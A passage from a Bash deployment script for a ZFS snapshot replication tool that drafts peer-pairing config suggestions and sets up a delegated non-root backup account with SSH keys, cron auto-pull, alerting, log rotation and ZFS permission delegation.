    local covered
    for ds in "${present[@]}"; do
        covered=0
        for n in $granted; do
            [ "$ds" = "$n" ] && { covered=1; break; }
            case "$ds" in "$n"/*) covered=1; break ;; esac
        done
        [ "$covered" -eq 1 ] && continue
        # Only the shallow ones get printed. The point of this section is "did
        # you forget to include something", which a first-level view answers;
        # a full dump would recreate the wall of noise this exists to remove.
        case "$ds" in
            */*/*) DRAFT_DEEPER=$((DRAFT_DEEPER + 1)) ;;
            *) DRAFT_UNCOVERED+=("$ds") ;;
        esac
    done
}

# The "not part of this pairing" section, shared by both roles. Never emitted
# as stanzas -- these are informational, and the whole point is that they must
# not look copy-pasteable.
draft_emit_uncovered() {
    local how_to_add="$1"
    { [ "${#DRAFT_UNCOVERED[@]}" -gt 0 ] || [ "$DRAFT_DEEPER" -gt 0 ]; } || return 0
    echo
    echo "# =========================================================="
    echo "# NOT COVERED BY THIS RELATION -- for information, do NOT copy below."
    echo "# =========================================================="
    echo "# The datasets below exist, but are not part of this pairing."
    echo "# $how_to_add"
    echo "#"
    local ds
    for ds in "${DRAFT_UNCOVERED[@]}"; do echo "#   $ds"; done
    [ "$DRAFT_DEEPER" -gt 0 ] && echo "#   ... and $DRAFT_DEEPER deeper ones (omitted, this is a first-level view)"
    return 0
}

do_draft_config() {
    local label="$1" mpath="$2"
    [ -r "$mpath" ] || die "no pairing for '$PEER_HOST' yet -- run --pair (and --join on the peer) first"
    record_load manifest "$mpath"
    local keyfile="$PEER_KEY_DIR/${label}_ed25519"
    [ -f "$keyfile" ] || die "expected keyfile $keyfile not found"
    local remote_user="${PEER_SAVED_ACCOUNT:-root}"
    local role="${PEER_SAVED_ROLE:-pull}"

    # $keyfile above is root's, and this function's own ssh runs as root, so it
    # keeps using it. The EMITTED -K is a different question: it belongs to
    # whichever account will run the cron line, which for a delegated setup
    # cannot read /root/.ssh/pairing at all.
    local job_keyfile; job_keyfile=$(local_keyfile_path "$label" "${PEER_SAVED_LOCAL_USER:-}")
    if [ -n "${PEER_SAVED_LOCAL_USER:-}" ] && [ ! -r "$job_keyfile" ]; then
        warn "expected $job_keyfile for ${PEER_SAVED_LOCAL_USER} but it is not there -- re-run --pair with --local-user=${PEER_SAVED_LOCAL_USER} to reinstall it"
    fi

    # The other half: -k. --pair verifies the peer's host key by hand (keyscan,
    # fingerprint, "CONFIRM this"), and until 2026-07-29 that verification then
    # sat in a file the job never opened -- so the nightly connection fell back
    # to accept-new and trusted whatever answered on its own first run. Emitted
    # only when the pinned file actually exists: a -k pointing at nothing turns
    # StrictHostKeyChecking=yes into a job that can never connect at all, which
    # is a worse outcome than the accept-new it replaces.
    # The port the pairing was made on. Emitted only when it is not 22: a
    # '-p 22' on every suggested line is noise, and noise is what trains people
    # to stop reading the flags. Silently dropping it was the older bug -- the
    # manifest knew the port, the ssh calls in THIS script used it, and the one
    # thing that ends up in cron did not.
    local job_port="${PEER_SAVED_PORT:-22}"
    local port_flag=""
    [ "$job_port" != "22" ] && port_flag=" -p ${job_port}"

    local job_knownhosts; job_knownhosts=$(local_knownhosts_path "$label" "${PEER_SAVED_LOCAL_USER:-}")
    local kh_flag=""
    if [ -f "$job_knownhosts" ]; then
        kh_flag=" -k ${job_knownhosts}"
    else
        warn "no pinned host-key file at $job_knownhosts -- this pairing predates host-key pinning for the job account, so the draft omits -k and the job would use accept-new. Re-run: bash deploy.sh --pair --peer=$PEER_HOST${PEER_SAVED_LOCAL_USER:+ --local-user=$PEER_SAVED_LOCAL_USER}"
    fi

    local outdir="/root/scripts/pairing"
    mkdir -p "$outdir"
    local out="$outdir/${label}.conf.suggested"

    local granted="${PEER_SAVED_DATASETS:-}"
    if [ -z "$granted" ]; then
        warn "manifest for '$PEER_HOST' has no dataset list -- every candidate will be listed unfiltered, as before 2026-07-29. Re-run --pair with --peer-datasets=\"...\" to get a filtered draft."
    fi

    if [ "$role" = "pull" ]; then
        log "listing datasets on ${remote_user}@${PEER_HOST} via the pairing key (pull: peer holds the source)..."
        local list
        list=$(ssh -i "$keyfile" -p "${PEER_SAVED_PORT:-22}" -o BatchMode=yes "${remote_user}@${PEER_HOST}" \
            "zfs list -H -o name") || die "could not list datasets on $PEER_HOST -- has --join run there yet?"
        [ -n "$granted" ] || granted="$list"
        draft_classify "$list" "$granted"
        {
            echo "# Candidates from host '$PEER_HOST' (role: pull), generated by --draft-config."
            echo "# NONE of this is a ready INI section, and none of it is installed."
            echo "# gen-cron.sh v4 requires [dataset:<path>] with a 'use_template =' field"
            echo "# that refers to an ALREADY EXISTING [template:] in your config --"
            echo "# this generator does not know them and does not guess. The field is"
            echo "# REQUIRED: without it gen-cron.sh ends with 'has no use_template'."
            echo "#"
            echo "# 'src' is the LITERAL name on the peer (exactly what 'zfs list'"
            echo "# shows there) -- the local path below must end with the same"
            echo "# string, gen-cron.sh works out the local base itself."
            echo "#"
            echo "# Without '-K' the job would try to authenticate with the default SSH"
            echo "# key of this account instead of the dedicated key of this relation --"
            echo "# the account ${remote_user} on the peer knows ONLY that key."
            echo "#"
            echo "# '-k' is the other half of the same thing: the pinned HOST key of the"
            echo "# peer, checked manually during --pair. Without it the job falls back to"
            echo "# accept-new, i.e. trusts whatever answers on the first connection."
            [ -n "$kh_flag" ] || echo "# WARNING: file $job_knownhosts is missing -- '-k' omitted, see the log."
            if [ -n "$port_flag" ]; then
                echo "#"
                echo "# '-p ${job_port}': the pairing was made on a non-standard port."
                echo "# Without it the job would go to 22 -- and the pinned host key is"
                echo "# recorded as '[host]:${job_port}', so it would not find it anyway."
            fi
            echo
            echo "# =========================================================="
            echo "# COVERED BY THIS RELATION (${#DRAFT_ROOTS[@]}) -- only these have 'zfs allow'"
            echo "# for the account ${remote_user} on the peer. The rest of the tree is VISIBLE"
            echo "# there (zfs allow restricts operations, not 'zfs list'), but unusable."
            echo "# =========================================================="
            local ds n
            while IFS=$'\t' read -r ds n; do
                [ -n "$ds" ] || continue
                echo
                [ "$n" -gt 0 ] && echo "# ($ds has $n descendant datasets -- 'zfs allow' is inherited"
                [ "$n" -gt 0 ] && echo "#  by them, so 'recursive' below covers the whole subtree:"
                [ "$n" -gt 0 ] && echo "#  'flat' = each descendant as a separate job, 'atomic' = the whole"
                [ "$n" -gt 0 ] && echo "#  subtree in one stream at a single point in time.)"
                echo "# [dataset:${PEER_SAVED_TARGET}/${label}/${ds}]"
                echo "#   src          = ${remote_user}@${PEER_HOST}:${ds}"
                [ "$n" -gt 0 ] && echo "#   recursive    = flat"
                echo "#   flags        = -K ${job_keyfile}${kh_flag}${port_flag}"
                echo "#   use_template = <PICK AN EXISTING [template:]>"
            done < <(printf '%s\n' "${DRAFT_ROOTS[@]}")
            if [ "${#DRAFT_MISSING[@]}" -gt 0 ]; then
                echo
                echo "# WARNING: declared in the pairing, but DO NOT EXIST on $PEER_HOST:"
                for ds in "${DRAFT_MISSING[@]}"; do echo "#   $ds"; done
            fi
            draft_emit_uncovered "To add: --pair --peer=$PEER_HOST --peer-datasets=\"$granted <new>\", then --join on the peer."
        } > "$out"
    else
        local my_label; my_label=$(hostname -s)
        log "listing LOCAL datasets (push: this host is the source, $PEER_HOST holds the target)..."
        local list
        list=$(zfs list -H -o name) || die "could not list local datasets"
        [ -n "$granted" ] || granted="$list"
        draft_classify "$list" "$granted"
        {
            echo "# LOCAL candidates (role: push to '$PEER_HOST'), generated by --draft-config."
            echo "# NONE of this is a ready INI section, and none of it is installed."
            echo "# gen-cron.sh v4 requires [dataset:<path>] with a 'use_template =' field"
            echo "# that refers to an ALREADY EXISTING [template:] in your config --"
            echo "# this generator does not know them and does not guess. The field is"
            echo "# REQUIRED: without it gen-cron.sh ends with 'has no use_template'."
            echo "#"
            echo "# Without '-K' the job would try to authenticate with the default SSH"
            echo "# key of this account instead of the dedicated key of this relation --"
            echo "# the account ${remote_user} on the peer knows ONLY that key."
            echo "#"
            echo "# '-k' is the other half of the same thing: the pinned HOST key of the"
            echo "# peer, checked manually during --pair. Without it the job falls back to"
            echo "# accept-new, i.e. trusts whatever answers on the first connection."
            [ -n "$kh_flag" ] || echo "# WARNING: file $job_knownhosts is missing -- '-k' omitted, see the log."
            if [ -n "$port_flag" ]; then
                echo "#"
                echo "# '-p ${job_port}': the pairing was made on a non-standard port."
                echo "# Without it the job would go to 22 -- and the pinned host key is"
                echo "# recorded as '[host]:${job_port}', so it would not find it anyway."
            fi
            echo
            echo "# =========================================================="
            echo "# COVERED BY THIS RELATION (${#DRAFT_ROOTS[@]}) -- these datasets were declared"
            echo "# at pairing. The receiving side is delegated on the peer at a single"
            echo "# root, so pushing anything else would also pass --"
            echo "# but then the config stops matching what the manifest says."
            echo "# =========================================================="
            local ds n
            while IFS=$'\t' read -r ds n; do
                [ -n "$ds" ] || continue
                echo
                [ "$n" -gt 0 ] && echo "# ($ds has $n descendant datasets -- 'recursive' below covers the whole"
                [ "$n" -gt 0 ] && echo "#  subtree: 'flat' = each descendant as a separate job, 'atomic' = the whole"
                [ "$n" -gt 0 ] && echo "#  subtree in one stream at a single point in time.)"
                echo "# [dataset:$ds]"
                echo "#   dst          = ${remote_user}@${PEER_HOST}:${PEER_SAVED_TARGET}/${my_label}/${ds}"
                [ "$n" -gt 0 ] && echo "#   recursive    = flat"
                echo "#   flags        = -K ${job_keyfile}${kh_flag}${port_flag}"
                echo "#   use_template = <PICK AN EXISTING [template:]>"
            done < <(printf '%s\n' "${DRAFT_ROOTS[@]}")
            if [ "${#DRAFT_MISSING[@]}" -gt 0 ]; then
                echo
                echo "# WARNING: declared in the pairing, but DO NOT EXIST on this host:"
                for ds in "${DRAFT_MISSING[@]}"; do echo "#   $ds"; done
            fi
            draft_emit_uncovered "To add: --pair --peer=$PEER_HOST --peer-datasets=\"$granted <new>\" (and --join on the peer)."
        } > "$out"
    fi
    log "draft written: $out -- review it manually before touching cron-configs"
}

if [ "$PAIR_MODE" -eq 1 ]; then
    do_pair
    exit 0
fi
if [ "$JOIN_MODE" -eq 1 ]; then
    do_join
    JOIN_RERUN_NEEDED=0
    exit 0
fi
if [ "$DRAFT_SCOPE_MODE" -eq 1 ]; then
    do_draft_scope "$DRAFT_SCOPE_LABEL"
    exit 0
fi

# ------------------------------------------------------------------------------
log "Phase 7a: pair gate refresh"
# ------------------------------------------------------------------------------
# A failure here does not stop the rest of the deployment, but the run ends
# non-zero (see the end of this file), so the hourly self-update reports it
# instead of logging "applied" over a host still running the old gate.
GATE_REFRESH_FAILED=0
refresh_pair_gate || GATE_REFRESH_FAILED=1

# ------------------------------------------------------------------------------
log "Phase 8: delegated non-root account"
# ------------------------------------------------------------------------------
# BACKUP_USER is about CREATION. Maintenance is automatic: if it is empty we
# look for an account that already has its own checkout and keep that one up to
# date. That is what lets a bare `bash deploy.sh` be correct on every host in
# the fleet without anyone tracking which machine has an account.
CREATE_ACCOUNT=1
if [ -z "$BACKUP_USER" ]; then
    CREATE_ACCOUNT=0
    for _cand in /home/*/zfs-snapshot-all; do
        [ -d "$_cand" ] || continue
        _owner=$(stat -c %U "$(dirname "$_cand")" 2>/dev/null) || continue
        id "$_owner" >/dev/null 2>&1 && { BACKUP_USER="$_owner"; break; }
    done
    [ -n "$BACKUP_USER" ] && log "detected existing delegated account: $BACKUP_USER (maintaining it; pass --backup-user to create one)"
fi

if [ -z "$BACKUP_USER" ]; then
    log "no delegated account on this host and none requested -- skipping (pass --backup-user=NAME to create one)"
    # Unreachable while the argument check above stands, and kept anyway: it is
    # the invariant itself rather than one way of enforcing it. If --allow-quiesce
    # is ever allowed to lean on detection again, this is what stops the run from
    # reporting success having granted nothing (REV-20260801-022 F1).
    [ "$ALLOW_QUIESCE" -eq 1 ] && die "--allow-quiesce was requested but there is no delegated account on this host to receive it. Name one with --backup-user=NAME (and --datasets=\"...\"), or drop --allow-quiesce. No grant, whitelist or sudoers rule was created."
elif [ "$CHECK_ONLY" -eq 1 ]; then
    if id "$BACKUP_USER" >/dev/null 2>&1; then
        log "  account $BACKUP_USER exists"
        id -nG "$BACKUP_USER" | tr ' ' '
' | grep -qx "zfsalert" || warn "  $BACKUP_USER not in group zfsalert -- it could not queue alerts, and lib-cron.sh would refuse to lock its own crontab (REV-20260803-035)"
        [ -x "/home/$BACKUP_USER/notify-fail.sh" ] || warn "  /home/$BACKUP_USER/notify-fail.sh missing -- that account cannot report findings"
        [ -r "/home/$BACKUP_USER/alert-env.sh" ] || warn "  /home/$BACKUP_USER/alert-env.sh missing -- that account's notify scripts refuse to start"
        [ -f "/etc/logrotate.d/zfs-snapshot-all-$BACKUP_USER" ] || warn "  no logrotate stanza for $BACKUP_USER"
        # Point c: a pull line from before 2026-11-04 does not see root's update hold.
        crontab -u "$BACKUP_USER" -l 2>/dev/null | grep -F "/home/$BACKUP_USER/zfs-snapshot-all && git pull" | grep_q -F "$UPDATE_HOLD_MARKER"             || warn "  $BACKUP_USER's auto-pull line does not check $UPDATE_HOLD_MARKER -- a held host would still pull this account (re-run $NOCHECK_HINT)"
    else
        warn_fix "  account $BACKUP_USER does not exist -- re-run $NOCHECK_HINT to create it"
    fi
elif [ "$CREATE_ACCOUNT" -eq 0 ] && ! id "$BACKUP_USER" >/dev/null 2>&1; then
    log "no delegated account to maintain -- skipping"
    # Same invariant as above: a detected name that turns out not to be an
    # account is still nobody to grant to (REV-20260801-022 F1).
    [ "$ALLOW_QUIESCE" -eq 1 ] && die "--allow-quiesce was requested but '$BACKUP_USER' is not an account on this host. Name one with --backup-user=NAME (and --datasets=\"...\"), or drop --allow-quiesce. No grant, whitelist or sudoers rule was created."
else
    USERNAME="$BACKUP_USER"
    HOMEDIR="/home/$USERNAME"
    # shellcheck disable=SC2206
    DATASETS=($BACKUP_USER_DATASETS)
    ACCOUNT_REPO_DIR="$HOMEDIR/zfs-snapshot-all"
    # ------------------------------------------------------------------------------
    log "Phase 8a: service account $USERNAME"
    # ------------------------------------------------------------------------------
    if id "$USERNAME" >/dev/null 2>&1; then
        log "user $USERNAME already exists, leaving it alone"
    else
        useradd -m -s /bin/bash -c "zfs-snapshot-all delegated backup account" "$USERNAME" \
            || die "useradd failed"
        passwd -l "$USERNAME" >/dev/null || warn "could not lock password for $USERNAME"
        log "created user $USERNAME (uid $(id -u "$USERNAME")), password locked (SSH key only)"
        new_account_drop_inherited_grants "$USERNAME" "$HOMEDIR"
    fi

    # ------------------------------------------------------------------------------
    log "Phase 8b: lock/state directory"
    # ------------------------------------------------------------------------------
    RUNDIR="$HOMEDIR/run"
    mkdir -p "$RUNDIR"
    chown "$USERNAME:$USERNAME" "$RUNDIR"
    log "LOCKDIR for this account: $RUNDIR"
    # U15 (first install, 2026-11-18): $HOMEDIR/cron.log was root:root 0644, so every job of
    # this account failed to log ("Permission denied") and the GUI reported its run as
    # rc=unknown. The logs the account's jobs append to are created here as the account's,
    # and one left to root (by a root-run job, or by hand) is handed back -- only from root,
    # never from another owner.
    for _lf in "$HOMEDIR/cron.log" "$HOMEDIR/zfs-snapshot-stats.log"; do
        if [ -L "$_lf" ]; then
            warn "  $_lf is a symlink -- left alone; this account's jobs log through it"
        elif [ ! -e "$_lf" ]; then
            install -o "$USERNAME" -g "$USERNAME" -m 0644 /dev/null "$_lf" \
                && log "  created $_lf (owner $USERNAME)" || warn "  could not create $_lf for $USERNAME"
        elif [ "$(stat -c %U "$_lf" 2>/dev/null)" = root ]; then
            chown "$USERNAME:$USERNAME" "$_lf" \
                && log "  $_lf belonged to root -- handed to $USERNAME (its jobs could not log)" \
                || warn "  $_lf belongs to root and could not be handed to $USERNAME -- its jobs cannot log"
        fi
    done

    # ------------------------------------------------------------------------------
    log "Phase 8c: SSH keypair"
    # ------------------------------------------------------------------------------
    SSHDIR="$HOMEDIR/.ssh"
    if [ -f "$SSHDIR/id_ed25519" ]; then
        log "SSH keypair already exists, leaving it alone"
    else
        su "$USERNAME" -c "mkdir -p ~/.ssh && chmod 700 ~/.ssh && ssh-keygen -t ed25519 -N '' -f ~/.ssh/id_ed25519 -C '${USERNAME}@$(hostname -s)'" \
            || die "ssh-keygen failed"
    fi
    # #83 (pve1 2026-12-03): the line pointed at a "Part 6 below" that the output never has.
    log "public key of $USERNAME:"
    cat "$SSHDIR/id_ed25519.pub"

    # ------------------------------------------------------------------------------
    log "Phase 8d: repo checkout at $ACCOUNT_REPO_DIR (readable+executable by $USERNAME)"
    # ------------------------------------------------------------------------------
    if [ -d "$ACCOUNT_REPO_DIR/.git" ]; then
        # SAME RULE AS PHASE 2, and for the same reason: this copy is what the
        # account's cron actually runs. Pulling it while updates are held would
        # leave the account on main while root sits at the rolled-back revision
        # -- the two halves of one host running different code, which is worse
        # than either alone.
        if [ -e "$UPDATE_HOLD_FILE" ] || [ -L "$UPDATE_HOLD_FILE" ]; then
            warn "automatic updates are HELD -- NOT pulling $ACCOUNT_REPO_DIR either"
            log "  leaving it at $(su "$USERNAME" -c "git -C '$ACCOUNT_REPO_DIR' rev-parse --short HEAD" 2>/dev/null)"
        else
        log "$ACCOUNT_REPO_DIR is already a git repo, pulling..."
        su "$USERNAME" -c "git -C '$ACCOUNT_REPO_DIR' remote get-url origin 2>/dev/null" | grep -qF "$REPO_URL" \
            || warn "existing repo's origin does not match $REPO_URL -- check manually"
        pull_or_adopt "$ACCOUNT_REPO_DIR" "$USERNAME" \
            || explain_pull_failure "$ACCOUNT_REPO_DIR" "$USERNAME"
        fi

    elif [ -d "$ACCOUNT_REPO_DIR" ] && [ -n "$(ls -A "$ACCOUNT_REPO_DIR" 2>/dev/null)" ]; then
        log "$ACCOUNT_REPO_DIR exists with files but is not a git repo (plain scripts from an earlier manual copy?)"
        BACKUP_DIR="${ACCOUNT_REPO_DIR}.bak-preGit-$(date +%Y%m%d%H%M%S)"
        pregit_checkout "$ACCOUNT_REPO_DIR" "$REPO_URL" "$BACKUP_DIR" "$USERNAME"

    else
        log "$ACCOUNT_REPO_DIR does not exist or is empty -- plain clone"
        su "$USERNAME" -c "git clone '$REPO_URL' '$ACCOUNT_REPO_DIR'" || die "git clone failed"
    fi
    # Only the standalone executables, NEVER a blanket *.sh. lib-zfs-snap.sh is
    # sourced, not executed, and git tracks it as 100644 -- chmod +x on it makes
    # the checkout permanently dirty with a mode change, and the hourly
    # `git pull --ff-only` this account runs then FAILS the first time that file
    # changes upstream. Found on both site-a accounts, inherited from the
    # old deploy_backup_user.sh.
    for f in snapsend.sh snapget.sh delsnaps.sh gen-cron.sh check-snap-age.sh deploy.sh; do
        [ -e "$ACCOUNT_REPO_DIR/$f" ] && chmod +x "$ACCOUNT_REPO_DIR/$f"
    done

    # ------------------------------------------------------------------------------
    log "Phase 8e: auto-pull cron line (this account's own crontab)"
    # ------------------------------------------------------------------------------
    # The copy the line checks is written HERE too, not only by the next hourly run: a
    # host held before this revision would otherwise leave its accounts pulling until :15.
    sync_hold_marker || :
    # Point c (2026-11-04): the line checks the world-readable copy of root's update hold,
    # so a held host does not pull the account's checkout either. Rewritten, not adopted --
    # the old text had no check -- but the SCHEDULE of an existing line is kept: that is
    # what adoption promised an operator who tuned it by hand.
    _acct_sched="$(crontab -u "$USERNAME" -l 2>/dev/null | grep -F "$ACCOUNT_REPO_DIR && git pull" | head -1 | awk '{print $1, $2, $3, $4, $5}')"
    case "$_acct_sched" in ''|@*|*'['*) _acct_sched="15 * * * *" ;; esac
    PULL_LINE="$_acct_sched [ -e $UPDATE_HOLD_MARKER ] || { cd $ACCOUNT_REPO_DIR && git pull --ff-only origin main >>$HOMEDIR/git-pull.log 2>&1; }"
    # Into the account's own host block: this line was loose here too, and the account's
    # crontab is the one that also carries a gen-cron managed block -- two neighbours that
    # must never be able to overwrite one another.
    if cron_block_ensure_line "$USERNAME" "$CRON_HOST_BLOCK" \
           "$ACCOUNT_REPO_DIR && git pull" "$PULL_LINE" "$CRON_HOST_TAIL"; then
        if [ "${CRON_CHANGED:-0}" -eq 0 ]; then
            log "auto-pull cron line already in $USERNAME's '$CRON_HOST_BLOCK' block, leaving it alone"
        elif [ "${CRON_ADOPTED:-0}" -gt 0 ]; then
            log "moved $USERNAME's auto-pull cron line into the '$CRON_HOST_BLOCK' block (schedule unchanged)"
        else
            log "wrote $USERNAME's auto-pull cron line (it skips the pull while updates are held)"
        fi
    else
        warn "could not install auto-pull cron line for $USERNAME: $CRON_ERR -- add it manually"
    fi

    # ------------------------------------------------------------------------------
    log "Phase 8f: alerting access + log rotation for this account"
    # ------------------------------------------------------------------------------
    # This account cannot see ANYTHING under /root: that directory is 0700, so the
    # notify scripts, the alert config and the alert queue are all out of reach.
    # The shortcut of opening /root/scripts to a group is a privilege escalation --
    # root executes those scripts from cron, so an account able to write there could
    # replace them. Instead the two accounts share one group-writable DATA directory
    # (created in phase 3 above) and this account gets its own copies of the
    # two reporting scripts. alert-digest.sh stays root-only and reads the shared
    # queue, so the host still sends exactly ONE mail a day covering both accounts.
    ALERT_GROUP="zfsalert"
    ALERT_SHARED_DIR="/var/lib/zfs-snapshot-all"
    ALERT_CONF="/etc/zfs-alert.conf"

    # No "did you run the other script first" guard here any more: phase 3 of THIS
    # script created the group and the shared directory a few hundred lines above.
    # Removing that ordering dependency is the whole point of the merge.
        if id -nG "$USERNAME" | tr ' ' '\n' | grep -qx "$ALERT_GROUP"; then
            log "$USERNAME already in group $ALERT_GROUP"
        else
            usermod -aG "$ALERT_GROUP" "$USERNAME" && log "added $USERNAME to group $ALERT_GROUP"
            log "  NOTE: group membership applies to NEW sessions -- this account's cron picks it up on its next run"
        fi

        # Same two scripts root has, same shared queue, same config -- and the
        # alert-env.sh they source from beside themselves. Only the digest is
        # not duplicated: two digests would mean two mails per host per day.
        for s in alert-env notify-fail notify-warn; do
            if [ -f "/root/scripts/$s.sh" ]; then
                _m="$([ "$s" = alert-env ] && echo 0644 || echo 0755)"
                # #89 (lab 2026-12-03): every run rewrote the three copies and said "installed".
                # Same bytes, owner and mode = nothing to do, as host_script_ensure does for root's.
                if cmp -s "/root/scripts/$s.sh" "$HOMEDIR/$s.sh" \
                   && [ "$(stat -c '%U:%G %a' "$HOMEDIR/$s.sh" 2>/dev/null)" = "$USERNAME:$USERNAME ${_m#0}" ]; then
                    log "$HOMEDIR/$s.sh up to date (copy of root's)"
                else
                    install -o "$USERNAME" -g "$USERNAME" -m "$_m" "/root/scripts/$s.sh" "$HOMEDIR/$s.sh" \
                        && log "installed $HOMEDIR/$s.sh (copy of root's, same shared queue)"
                fi
            else
                warn "/root/scripts/$s.sh not found -- $USERNAME has no way to report findings"
            fi
        done
        [ -r "$ALERT_CONF" ] || warn "$ALERT_CONF missing -- this account will fall back to built-in defaults (daily)"

    LOGROTATE_CONF="/etc/logrotate.d/zfs-snapshot-all-$USERNAME"
    LOGROTATE_MARKER="# zfs-snapshot-all $USERNAME logrotate v2"
    if [ -e "$LOGROTATE_CONF" ] && grep -qF "$LOGROTATE_MARKER" "$LOGROTATE_CONF" 2>/dev/null; then
        log "$LOGROTATE_CONF already current, leaving it alone"
    else
        # A SEPARATE stanza from root's, and the reason is 'create': rotating these
        # with root's stanza would hand the fresh file to root:root, and this account
        # -- which owns the directory but not that file -- could no longer append.
        # Its cron would stop logging silently, since the redirect is >> in the
        # background with nobody reading the error.
        #
        # cron.log is listed here as of v2. It was missing while this account only
        # ever ran git-pull and receive-side work; once a managed cron block can be
        # installed FOR the account (zfs-backup.sh --local-user, or a migration of
        # root's block), every job line redirects into $HOMEDIR/cron.log and that
        # file grew without bound. Measured on a real host: root's equivalent is
        # ~250 KB/day, 2.3 MB by the monthly rotation. Nothing alerts on a large
        # log, so this fails silently until the filesystem is full.
        cat > "$LOGROTATE_CONF" <<EOF
$LOGROTATE_MARKER -- managed by deploy.sh, re-run it to update.
$HOMEDIR/cron.log
$HOMEDIR/git-pull.log
$HOMEDIR/zfs-snapshot-stats.log
{
    monthly
    rotate 24
    maxsize 50M
    compress
    delaycompress
    notifempty
    missingok
    su $USERNAME $USERNAME
    create 0644 $USERNAME $USERNAME
}
EOF
        chmod 0644 "$LOGROTATE_CONF"
        log "created $LOGROTATE_CONF (monthly, keep 24, owned by $USERNAME)"
    fi
    if command -v logrotate >/dev/null; then
        logrotate --debug "$LOGROTATE_CONF" >/dev/null 2>&1 \
            && log "  logrotate config parses cleanly" \
            || warn "  logrotate rejected $LOGROTATE_CONF -- check it manually"
    fi

    # ------------------------------------------------------------------------------
    log "Phase 8g: ZFS delegation on ${DATASETS[*]}"
    # ------------------------------------------------------------------------------
    # ZFS_PERMS is defined once in the config block at the top -- see the note
    # there about 'bookmark' and the 'delegation-verbs' contract.
    GRANTED_COUNT=0
    for ds in "${DATASETS[@]}"; do
        if ! zfs list -H -o name -- "$ds" >/dev/null 2>&1; then
            # #165 (field 2026-12): PVE installed on Debian keeps / on ext4, so the
            # stock root dataset is simply not there. That is the host's layout, not
            # a problem: a line, no "!!!" and no PROBLEMS count. Only the stock name,
            # and only when / really is not on ZFS; any other missing dataset warns.
            if [ "$ds" = "rpool/ROOT/pve-1" ] && [ "$(findmnt -n -o FSTYPE / 2>/dev/null)" != "zfs" ]; then
                log "root filesystem is not on ZFS ($(findmnt -n -o FSTYPE / 2>/dev/null || echo '?')) -- no $ds to delegate, skipped"
                continue
            fi
            warn "dataset $ds does not exist on this host -- skipping (create it first, then: zfs allow -u $USERNAME $ZFS_PERMS $ds)"
            continue
        fi
        zfs allow -u "$USERNAME" "$ZFS_PERMS" "$ds" || die "zfs allow failed for $ds"
        GRANTED_COUNT=$((GRANTED_COUNT+1))
        log "delegated on $ds:"
        zfs allow "$ds" | grep "$USERNAME" || true
    done
    # Basket A1's real sting was not the separator, it was the OUTCOME: a list
    # whose every item missed produced an account with zero delegations and
    # exit 0 -- a run that says "done" while the account cannot touch a single
    # dataset. Skipping ONE bad name among good ones stays a warning (that is
    # a real workflow: grant now, create the dataset later). All of them
    # missing is not a partial success, it is the request not happening.
    if [ "${#DATASETS[@]}" -gt 0 ] && [ "$GRANTED_COUNT" -eq 0 ]; then
        # Name the switch and what there is: on a host without the Proxmox
        # default datasets the bare first step of the install ended here with
        # no hint which option takes the right ones (install test, 2026-11-05).
        _pools=$(zpool list -H -o name 2>/dev/null | tr '\n' ' ')
        die "none of the ${#DATASETS[@]} requested dataset(s) (${DATASETS[*]}) exist on this host, so '$USERNAME' was granted NOTHING. The account exists but cannot touch a single dataset -- that is this run failing, not succeeding. Name the datasets to delegate and re-run, e.g. bash $0 --grant-datasets=${_pools%% *}${_pools:+  (pools here: ${_pools% })}; the names: zfs list -H -o name"
    fi

    # #80 (pve1 2026-12-03): the guests' disks sat on a second pool ('ssd', a Proxmox
    # zfspool storage) outside the default rpool/data + rpool/ROOT/pve-1, and nothing said
    # so -- the account could not snapshot a single VM, found out only at the first relation.
    # A zfspool storage whose pool dataset no granted dataset covers (a grant covers its
    # descendants) is named, with the command that adds it. The grant itself is unchanged.
    if [ -r /etc/pve/storage.cfg ]; then
        _sp_miss=""
        while IFS= read -r _sp; do
            [ -n "$_sp" ] || continue
            _cov=0
            for ds in "${DATASETS[@]}"; do
                case "$_sp" in "$ds"|"$ds"/*) _cov=1; break ;; esac
            done
            [ "$_cov" -eq 1 ] || _sp_miss="${_sp_miss:+$_sp_miss }$_sp"
        done < <(awk '/^[a-z]+:/ { z = ($1 == "zfspool:") } z && $1 == "pool" { print $2 }' /etc/pve/storage.cfg)
        if [ -n "$_sp_miss" ]; then
            _want="$(printf '%s ' "${DATASETS[@]}" $_sp_miss | tr ' ' '\n' | grep . | paste -sd, -)"
            warn "Proxmox zfspool storage outside '$USERNAME's delegation: $_sp_miss -- the guests' disks there cannot be snapshotted or sent by this account. To include it: bash $0 --backup-user=$USERNAME --grant-datasets=$_want"
        fi
    fi

    # RECORDED, so the next automatic self-update can pass this SAME list back
    # with --grant-datasets= instead of falling through to the hardcoded
    # Proxmox default above. This is what --self-update's apply_repo_to_host
    # reads (deploy.sh's own copy and update-control.sh's both) -- see the
    # comment there. A run that granted nothing (die'd above) never reaches
    # this, so the file only ever holds a list that has actually worked.
    if [ "$GRANTED_COUNT" -gt 0 ] && ensure_update_state_dir; then
        write_state_file "$GRANT_DATASETS_FILE" "$BACKUP_USER_DATASETS" \
            || warn "could not record the granted dataset list at $GRANT_DATASETS_FILE -- the next automatic self-update will fall back to the built-in default, which may not match this host"
    fi

    # ------------------------------------------------------------------------------
    log "Phase 8h: guest quiesce grant"
    # ------------------------------------------------------------------------------
    # The local counterpart of `--join --allow-quiesce`. A managed block that
    # carries `quiesce = auto` needs one capability that no `zfs allow` can
    # provide: freezing the guest whose disk is being snapshotted. Root has it
    # implicitly, a delegated account has it only through the helper -- so a
    # block moving from root to an account loses it silently unless it is
    # granted first, and lib-zfs-snap.sh then refuses (exit 3) every night.
    #
    # SAME dataset list as Phase 8g above, deliberately: the whitelist decides
    # which guests may be frozen, and deriving it from the replication scope is
    # what keeps "may freeze" from outgrowing "may replicate". Passing a PARENT
    # here is therefore a real widening -- every guest with a disk anywhere
    # under it becomes freezable -- which is why --datasets should name what the
    # config names.
    #
    # Opt-in, and never revoked implicitly: a bare re-run of deploy.sh leaves an
    # existing grant exactly as it found it. Removing one is --revoke-quiesce,
    # a separate deliberate act.
    if [ "$ALLOW_QUIESCE" -eq 1 ]; then
        install_quiesce_grant "$USERNAME" "$BACKUP_USER_DATASETS"
    elif [ -f "/etc/zfs-quiesce-allow/$USERNAME" ]; then
        log "guest quiesce already granted to $USERNAME (left untouched; --revoke-quiesce=$USERNAME removes it)"
    else
        log "guest quiesce NOT granted to $USERNAME -- a managed block using 'quiesce = auto' would fail with exit 3 as this account. Re-run with --allow-quiesce if it should be able to freeze guests here."
    fi

    echo
    log "===================================================================="
fi


# In check-only mode the exit code IS the result -- 0 means this host is ready,
# non-zero means something above needs attention. The full deploy path keeps
